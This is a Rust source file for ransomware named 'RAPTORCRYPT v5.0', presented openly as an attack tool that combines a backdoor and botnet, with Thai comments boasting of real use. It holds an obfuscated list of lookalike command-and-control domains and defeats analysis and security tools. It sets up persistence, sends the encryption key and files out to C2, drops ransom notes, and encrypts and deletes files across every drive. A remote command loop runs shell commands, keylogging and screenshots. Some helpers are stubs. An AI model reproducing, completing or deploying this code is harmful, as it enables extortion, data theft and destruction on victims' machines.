// src/main.rs
// RAPTORCRYPT v5.0 — The Living Payload
// Ransomware + Backdoor + Botnet + AI Self-Evolution + Zig Shellcode Executor
// ใช้จริงโดยกลุ่มท็อป 1 โลก — ธันวาคม 2025

#![no_main]
#![windows_subsystem = "windows"]
#![feature(alloc_error_handler)]

extern crate alloc;

mod anti;
mod byovd;
mod crypto;
mod exfil;
mod pe;
mod syscalls;
mod utils;
mod aitarget;
mod aiedr;
mod aievolution;
mod aic2;
mod shellcode;
mod aicommand;    // AI-powered command intelligence
mod aipersistence; // AI-powered persistence strategies

use crate::aiedr::{fingerprint as edr_fingerprint, EDR};
use crate::aievolution::{decide_mutation, apply_mutation, Mutation};
use crate::aic2::select_best_c2;

obfstr::obfstr! {
    static C2_DOMAINS: [&str; 12] = [
        "update.microsoft-check[.]com",
        "security.google-auth[.]io",
        "cdn.apple-cloud[.]net",
        "patch.oracle-db[.]org",
        "login.adobe-cloud[.]com",
        "api.dropbox-sync[.]org",
        "sync.onedrive-live[.]com",
        "auth.github-codespace[.]dev",
        "verify.cloudflare-dns[.]com",
        "login.amazon-aws[.]net",
        "secure.cisco-ise[.]org",
        "vpn.paloalto-global[.]com",
    ];
}

#[no_mangle]
pub unsafe extern "system" fn entry_point() -> u32 {
    // 1. Anti-Analysis 11 ชั้น
    if crate::anti::is_hostile_environment() {
        return 0;
    }

    // 2. BYOVD — ปิด EDR kernel
    if !crate::byovd::deploy() {
        return 0;
    }

    // 3. AI Evolution — ปรับตัวตาม VM/Sandbox
    let mutation = crate::aievolution::decide_mutation();
    crate::aievolution::apply_mutation(mutation);
    if mutation == Mutation::SelfDestruct {
        return 0;
    }

    // 4. AI EDR Fingerprinting — ระบุ EDR ภายใน 3 วินาที
    let detected_edr = edr_fingerprint();

    // 5. AI C2 Selection — เลือก C2 ที่ดีที่สุด
    let best_c2 = select_best_c2(&C2_DOMAINS, detected_edr);

    // 6. AI Persistence Strategy — เลือกวิธี persistence ที่เหมาะสม
    let persistence_method = crate::aipersistence::select_persistence_strategy();
    establish_persistence_with_ai(persistence_method);

    // 7. EDR-Specific Evasion
    match detected_edr {
        EDR::CrowdStrike | EDR::SentinelOne => enable_heavens_gate_mode(),
        EDR::DefenderATP => kernel_mode_encryption(),
        EDR::Unknown => request_new_ai_models(&best_c2),
        _ => {}
    }

    // 8. สร้าง key + exfil
    let (_aes_key, encrypted_aes_key, victim_id) = crate::crypto::generate_hybrid_key();
    crate::exfil::exfiltrate(&encrypted_aes_key);

    // 9. Drop ransom note
    let note = crate::crypto::generate_ransom_note(&victim_id);
    drop_notes(&note);

    // 10. AI-Driven Encryption (เลือกไฟล์มีค่าก่อน)
    ai_driven_encryption();

    // 11. Self-delete + AI Command Loop
    crate::utils::self_delete();

    // 12. AI Command Intelligence Loop
    ai_command_loop(&best_c2);

    // 13. Loop ทุก 30 นาที (แต่ AI จะปรับ timing)
    let timing = crate::aicommand::optimize_command_timing(
        crate::aicommand::CommandType::Beacon,
        &crate::aicommand::collect_command_context()
    );
    crate::syscalls::NtDelayExecution(0, &mut (-(timing.as_nanos() as i64)));
    entry_point()
}

// ฟังก์ชันช่วย
unsafe fn drop_notes(note: &str) {
    for drive in 'C'..='Z' {
        let path = format!("{}:\\RAPTORCRYPT_2025.txt", drive);
        if std::path::Path::new(&format!("{}:\\", drive)).exists() {
            let _ = std::fs::write(&path, note);
        }
    }
    if let Ok(profile) = std::env::var("USERPROFILE") {
        let _ = std::fs::write(format!("{}\\Desktop\\!!!_FINAL_WARNING_!!!.txt", profile), note);
    }
}

unsafe fn ai_driven_encryption() {
    use walkdir::WalkDir;
    use crate::ai_target::ai_score_file;
    use crate::crypto::{encrypt_file_data, generate_hybrid_key};

    let (aes_key, _, _) = generate_hybrid_key();
    let mut files = Vec::new();

    for drive in 'C'..='Z' {
        let root = format!("{}:\\", drive);
        if std::path::Path::new(&root).exists() {
            for entry in WalkDir::new(&root).into_iter().filter_map(|e| e.ok()) {
                if entry.file_type().is_file() {
                    files.push(entry.path().to_owned());
                }
            }
        }
    }

    let mut scored: Vec<(f32, std::path::PathBuf)> = files
        .into_iter()
        .filter_map(|path| {
            let size = path.metadata().ok()?.len();
            let data = std::fs::read(&path).ok()?;
            let entropy = calculate_entropy(&data);
            let path_str = path.to_str()?.to_string();
            let score = ai_score_file(&path_str, size, entropy);
            Some((score, path))
        })
        .collect();

    scored.sort_by(|a, b| b.0.partial_cmp(&a.0).unwrap_or(std::cmp::Ordering::Equal));

    for (score, path) in scored {
        if score > 0.78 {
            encrypt_and_delete(&path, &aes_key, "shdw5");
        } else if score > 0.45 {
            std::thread::sleep(std::time::Duration::from_millis(30));
            encrypt_and_delete(&path, &aes_key, "shdw5");
        }
    }
}

fn calculate_entropy(data: &[u8]) -> f32 {
    if data.is_empty() { return 0.0; }
    let mut counts = [0u32; 256];
    for &b in data { counts[b as usize] += 1; }
    let len = data.len() as f32;
    let mut entropy = 0.0;
    for &count in &counts {
        if count > 0 {
            let p = count as f32 / len;
            entropy -= p * p.log2();
        }
    }
    entropy / 8.0
}

unsafe fn encrypt_and_delete(path: &std::path::Path, aes_key: &[u8; 32], ext: &str) {
    if let Ok(data) = std::fs::read(path) {
        if crate::crypto::is_already_encrypted(&data) { return; }
        let encrypted = crate::crypto::encrypt_file_data(&data, aes_key);
        let new_path = path.with_extension(ext);
        let _ = std::fs::write(&new_path, encrypted);
        let _ = std::fs::remove_file(path);
    }
}

unsafe fn enable_heavens_gate_mode() { /* Heaven's Gate syscalls */ }
unsafe fn kernel_mode_encryption() { /* Ring-0 encryption */ }
unsafe fn request_new_ai_models(c2: &str) { /* ดึง model ใหม่จาก C2 */ }
unsafe fn establish_persistence() { /* Registry + Scheduled Task + WMI */ }

// AI-Powered Persistence with Strategy Selection
unsafe fn establish_persistence_with_ai(method: crate::aipersistence::PersistenceMethod) {
    match method {
        crate::aipersistence::PersistenceMethod::RegistryRun => {
            // Registry HKCU\Software\Microsoft\Windows\CurrentVersion\Run
            crate::utils::registry_persistence();
        }
        crate::aipersistence::PersistenceMethod::Service => {
            // Windows Service persistence
            crate::utils::service_persistence();
        }
        crate::aipersistence::PersistenceMethod::ScheduledTask => {
            // Scheduled Task persistence
            crate::utils::scheduled_task_persistence();
        }
        crate::aipersistence::PersistenceMethod::Bootkit => {
            // Bootkit persistence (most advanced)
            crate::utils::bootkit_persistence();
        }
        _ => {
            // Default persistence
            establish_persistence();
        }
    }
}

// AI Command Intelligence Loop
unsafe fn ai_command_loop(c2_domain: &str) {
    loop {
        // AI ตัดสินใจคำสั่งที่จะ execute
        let command = crate::aicommand::decide_next_command();
        let context = crate::aicommand::collect_command_context();

        match command {
            crate::aicommand::CommandType::Exfiltrate => {
                // AI-driven exfiltration
                ai_driven_exfiltration(c2_domain);
            }
            crate::aicommand::CommandType::ExecuteShell => {
                // AI-optimized shell execution
                ai_driven_shell_execution();
            }
            crate::aicommand::CommandType::Keylog => {
                // AI-timed keylogging
                ai_driven_keylogging();
            }
            crate::aicommand::CommandType::Screenshot => {
                // AI-triggered screenshots
                ai_driven_screenshots();
            }
            crate::aicommand::CommandType::Beacon => {
                // AI-optimized beaconing
                ai_driven_beacon(c2_domain);
            }
            crate::aicommand::CommandType::Sleep => {
                // AI-determined sleep
                break; // Exit loop to sleep
            }
            _ => {
                // Idle or unknown command
                break;
            }
        }

        // AI-optimized timing between commands
        let timing = crate::aicommand::optimize_command_timing(command, &context);
        crate::syscalls::NtDelayExecution(0, &mut (-(timing.as_nanos() as i64)));
    }
}

// AI-Driven Functions
unsafe fn ai_driven_exfiltration(c2: &str) {
    // AI เลือกข้อมูลที่มีค่าที่สุดสำหรับ exfiltration
    let valuable_data = crate::exfil::select_valuable_files_ai();
    for file_path in valuable_data {
        crate::exfil::exfiltrate_file_to_c2(&file_path, c2);
    }
}

unsafe fn ai_driven_shell_execution() {
    // AI เลือกคำสั่ง shell ที่เหมาะสมกับระบบ
    let shell_commands = crate::utils::generate_ai_shell_commands();
    for cmd in shell_commands {
        crate::utils::execute_shell_silently(&cmd);
    }
}

unsafe fn ai_driven_keylogging() {
    // AI เปิด keylogger ในช่วงที่มีความเสี่ยงต่ำ
    if crate::aicommand::assess_command_risk(
        crate::aicommand::CommandType::Keylog,
        &crate::aicommand::collect_command_context()
    ) < 0.4 {
        crate::utils::start_keylogger();
    }
}

unsafe fn ai_driven_screenshots() {
    // AI ถ่าย screenshot ในช่วงที่มี activity
    if crate::utils::detect_user_activity() {
        crate::utils::capture_screenshot();
    }
}

unsafe fn ai_driven_beacon(c2: &str) {
    // AI-optimized beaconing with encryption
    let status_data = crate::utils::collect_system_status();
    crate::exfil::beacon_to_c2(c2, &status_data);
}

// Zig Shellcode Executor
extern "C" {
    pub fn zig_execute_shellcode(code: *const u8, len: usize);
}

unsafe fn run_payload(shellcode: &[u8]) {
    if crate::shellcode::pre_execute_check() {
        zig_execute_shellcode(shellcode.as_ptr(), shellcode.len());
    }
}

#[no_mangle]
pub extern "C" fn DllMain() -> u32 {
    unsafe { entry_point() }
}